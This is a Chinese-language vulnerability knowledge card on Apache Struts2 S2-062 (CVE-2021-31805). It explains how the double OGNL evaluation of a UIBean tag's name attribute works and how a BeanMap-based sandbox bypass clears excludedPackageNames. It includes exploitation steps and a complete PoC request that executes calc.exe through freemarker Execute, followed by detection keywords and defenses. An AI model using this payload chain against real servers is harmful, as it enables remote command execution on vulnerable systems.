---
id: web-java-framework-struts2-s2-062-uibean-name-double-ognl-beanmap-sandbox
title: Struts2 S2-062（CVE-2021-31805）UIBean name 二次 OGNL 求值：用户可控 name 属性 + BeanMap 沙箱绕过执行命令
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-s2-062-uibean-name-double-ognl-beanmap-sandbox-bypass
aliases:
- S2-062
- CVE-2021-31805
- Struts2 2.5.29 RCE
- UIBean name 二次解析
- null
- excludedPackageNames 清空
- Struts2 沙箱绕过
tags:
- java
- struts2
- ognl
- expression-injection
- rce
- doubles-evaluation
- sandbox-bypass
- beanmap
- freemarker
cve:
- CVE-2021-31805
severity: critical
confidence: high
status: verified
affected_versions: 2.0.0 <= Apache Struts2 <= 2.5.29
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V821
  verified_at: '2026-11-15T15:56:53+08:00'
  notes: 已读全文与22张图核对：CVE-2021-31805/S2-061修复不完整、版本2.0.0<=Struts2<=2.5.29、pom改2.5.26、jsp name="%{payload}"、action payload属性、ComponentTagSupport.doStartTag/doEndTag→UIBean.end→evaluateParams、findString第一次求值→completeExpressionIfAltSyntax→recursion false→findValue第二次求值返回9（图10-20）、v2.5.26后org.apache.tomcat/catalina.core进excludedPackageNames（图21）、#@BeanMap@{}新构造与setBean链清空excludedPackageNames/excludedClasses、freemarker Execute exec回显计算器（图22）均与原文一致。affected_versions已按原文利用范围设置，未改动。与既有S2-001卡（CVE-2007-4556，2.0.0-2.0.8，表单回填translateVariables）对比：CVE、版本、注入入口（name属性二次求值 vs value回填递归）与BeanMap沙箱绕过PoC均不同，dedup判likely_duplicate/append_scenario的差异理由成立；dup-scan未涉及。注意：原文称S2-001修复后altSyntax默认关闭但调试环境altSyntax=true，卡片如实在触发条件中标注该环境事实，并非原文明确给出的必要条件。未执行PoC。
---

## 一句话结论

S2-062（CVE-2021-31805）是 S2-061 修复不完整：UIBean 标签的 `name` 属性在 `evaluateParams` 中先被 `findString` 求值一次，标签无 `value` 时又被 `completeExpressionIfAltSyntax` 包上 `%{}` 交给 `findValue` 再求值一次；当 `name` 引用了用户可控的动作属性（如 `name="%{payload}"`，payload 来自请求参数），用户输入就成了第二次 OGNL 求值的表达式。由于 2.5.26 起 `org.apache.tomcat` 被加入黑名单，改用 OGNL 静态构造语法 `#@org.apache.commons.collections.BeanMap@{}` 创建 BeanMap，沿 setBean 链清空 MemberAccess 的 `excludedPackageNames`/`excludedClasses`，最后借 `freemarker.template.utility.Execute` 执行任意命令。

## 原理

- **二次求值的发生点**：`ComponentTagSupport.doEndTag()` → `UIBean.end()` → `evaluateParams()`。在 `evaluateParams` 中：
  1. `if (this.name != null) { name = findString(this.name); addParameter("name", name); }` —— 第一次 OGNL 求值，把 `name="%{payload}"` 解析成请求参数 payload 的值（例如 `3*3`）；
  2. 之后进入 `else if (name != null)` 分支，`completeExpressionIfAltSyntax(name)` 在 altSyntax 为 true 且字符串不含 `%{}` 时自动包装成 `%{3*3}`；
  3. `recursion(name)` 对原始 `3*3` 返回 false，于是走 `findValue(expr, valueClazz)` —— 第二次 OGNL 求值，`3*3` 被当表达式执行得到 `9`，出现在标签的 value 中。
- **为什么是"修复不完整"**：S2-061 的修复在最终解析前对 `name` 做了递归检查，但前面的 `findString(name)` 已经把用户数据解析了一次，且解析结果仍会被再次包装求值；对于没有 `value`、`name` 引用用户输入的一类 UIBean 标签，二次解析依然成立，因此 S2-062 与 S2-061 是同一类问题的新入口。
- **利用语义**：第一次求值把 `%{payload}` 解析为用户提交的字符串，第二次求值把该字符串当 OGNL 表达式执行；因此 `payload` 直接写入要执行的 OGNL 表达式即可，不需要闭合 JSP 标签。
- **沙箱与黑名单**：Struts2 通过 SecurityMemberAccess 的 `excludedPackageNames`/`excludedClasses` 拦截危险类。S2-061 的常见 payload 用 `#application['org.apache.tomcat.InstanceManager'].newInstance('org.apache.commons.collections.BeanMap')` 拿 BeanMap；v2.5.26 起 `org.apache.tomcat`（及 `org.apache.catalina.core.` 等）被加入 excludedPackageNames，该路径失效。
- **新的对象构造原语**：OGNL 静态语法 `#@org.apache.commons.collections.BeanMap@{}` 可以直接构造一个空 BeanMap（等价于 `new BeanMap()`），不经过被黑名单的 Tomcat 类，从而重新获得 BeanMap。
- **为什么 BeanMap 能改 MemberAccess**：BeanMap 把 JavaBean 的属性暴露为 Map 键。三次 setBean 分别把 `struts.valueStack`、ValueStack 的 `context`（ActionContext）、`context.memberAccess`（SecurityMemberAccess）包成 Map；随后 `put('excludedPackageNames', emptySet)` / `put('excludedClasses', emptySet)` 通过 BeanMap 的属性写回，把黑名单清空。`#@...BeanMap@{}.keySet()` 取空 BeanMap 的 keySet 即空集合，作为清空后的黑白名单值。
- **最终执行**：黑名单清空后，取 `#application`（ServletContext 属性）中的 `org.apache.tomcat.InstanceManager`，`newInstance('freemarker.template.utility.Execute')` 得到 Freemarker 的 Execute 工具类，调用 `exec({'calc.exe'})` 执行系统命令。
- **拼接技巧**：每个赋值表达式后接 `.toString().substring(0,0)` 返回空串，用 `+` 把多个带副作用的表达式串成一条合法 OGNL 表达式，既按顺序执行又不污染最终结果。

## 触发条件

- Apache Struts2 版本 2.0.0 – 2.5.29。
- 页面存在 UIBean 标签（`<s:label>`、`<s:textfield>` 等），其 `name` 属性引用了用户可控的值（如 `name="%{payload}"`），且未设置 `value` 属性——这是二次求值分支成立的必要组合。
- altSyntax 处于开启状态（`completeExpressionIfAltSyntax` 才会包 `%{}`；调试环境中断点显示 altSyntax 为 true）。
- 应用 classpath 中存在 `commons-collections`（BeanMap）与 `freemarker`（Execute），或者其它可替代的 gadget。
- 攻击者能提交对应请求参数控制该动作属性。

## 利用步骤

1. 搭建/定位版本范围内的 Struts2 应用，页面使用 `<s:label id="test2" name="%{payload}"/>` 这类 `name` 引用请求参数、无 `value` 的 UIBean 标签。
2. 探测二次求值：访问 `?payload=3*3`，页面该标签 value 变为 `9`（第一次求值得到 `3*3`，第二次求值得到 `9`），确认注入点。
3. 验证黑名单：先用 S2-061 的 `#application['org.apache.tomcat.InstanceManager'].newInstance('org.apache.commons.collections.BeanMap')` 路径，2.5.26+ 会因 org.apache.tomcat 被列入 excludedPackageNames 而失败。
4. 改用 `#@org.apache.commons.collections.BeanMap@{}` 构造 BeanMap，按 valueStack → context → memberAccess 三次 setBean 定位 SecurityMemberAccess。
5. put 清空 `excludedPackageNames` 与 `excludedClasses`，再用 InstanceManager 实例化 freemarker Execute，`exec({'calc.exe'})` 执行命令。
6. 将完整表达式作为 payload 参数提交（POST/GET 均可，注意 URL 编码），观察命令执行。

## PoC

```http
POST /SimpleStruts_war/S2061.action HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

payload=(#request.map=#@org.apache.commons.collections.BeanMap@{}).toString().substring(0,0)
+(#request.map.setBean(#request.get('struts.valueStack')) == true).toString().substring(0,0)
+(#request.map2=#@org.apache.commons.collections.BeanMap@{}).toString().substring(0,0)
+(#request.map2.setBean(#request.get('map').get('context')) == true).toString().substring(0,0)
+(#request.map3=#@org.apache.commons.collections.BeanMap@{}).toString().substring(0,0)
+(#request.map3.setBean(#request.get('map2').get('memberAccess')) == true).toString().substring(0,0)
+(#request.get('map3').put('excludedPackageNames',#@org.apache.commons.collections.BeanMap@{}.keySet()) == true).toString().substring(0,0)
+(#request.get('map3').put('excludedClasses',#@org.apache.commons.collections.BeanMap@{}.keySet()) == true).toString().substring(0,0)
+(#application.get('org.apache.tomcat.InstanceManager').newInstance('freemarker.template.utility.Execute').exec({'calc.exe'}))
```

以上为单行表达式（示例中为便于阅读换行）；实际提交前需整体 URL 编码。探测用最小 payload 为 `payload=3*3`，页面回显 `9` 即二次求值成立；完整 payload 执行后弹出计算器。

## 变体与关联

- 变体：`#@class@{}` 静态构造语法可用于实例化其它可被黑名单放过的类；BeanMap 换其它 bean-to-map 组件也能改 MemberAccess，核心是"清空 excludedPackageNames/excludedClasses 后恢复危险类访问"。
- 关联：前序漏洞与同族成因见 [[web-java-framework-struts2-s2-001-form-repopulate-ognl-rce]]（表单回填的 `%{...}` 二次解析，版本与入口不同）。
- 关联：OGNL 新版黑名单的其它绕过思路见 [[web-java-expression-ognl-high-version-reflection-invoke-bypass]]（反射 Method.invoke 绕过 `_useStricterInvocation`，与本卡的 Struts2 MemberAccess 黑名单是两套机制）。
- 关联：Struts2 其它 OGNL 注入入口见 [[web-java-framework-struts2-s2-016-legacy-version-ognl-rce]]、[[web-java-framework-struts2-s2-067-ognl-upload-filename-bypass]]。
- 边界：标签 `name` 不是用户可控/`value` 已设置时二次求值分支不成立；altSyntax 关闭时不会自动包装 `%{}`；classpath 缺少 commons-collections 或 freemarker 时需换 gadget；WAF 拦截 `%{`、`#@` 或 OGNL 关键字时需编码/拆分绕过。

## 检测与防御

- 检测：请求参数中出现 `%{`、`#@`、`BeanMap`、`setBean`、`excludedPackageNames`、`freemarker.template.utility.Execute` 等组合；同一参数出现算术探测（如 `3*3`）后返回 9；后台日志中出现异常 OGNL 求值或类实例化。
- 防御：升级到 Struts 2.5.30+（官方修复版本）；避免在标签属性中用 `%{}` 包裹用户可控数据（改用 `<s:property>` 或不回显）；无法升级时限制/移除 commons-collections、freemarker 等非必要依赖，并在 WAF/网关阻断 `%{`、`#@`、`@class@` 形态的输入。
- 加固：保持 Struts2 OGNL 成员访问限制为默认严格模式，不要为兼容业务放开静态方法/构造器访问；对模板与标签参数做白名单校验；统一错误页避免表达式求值差异外泄。
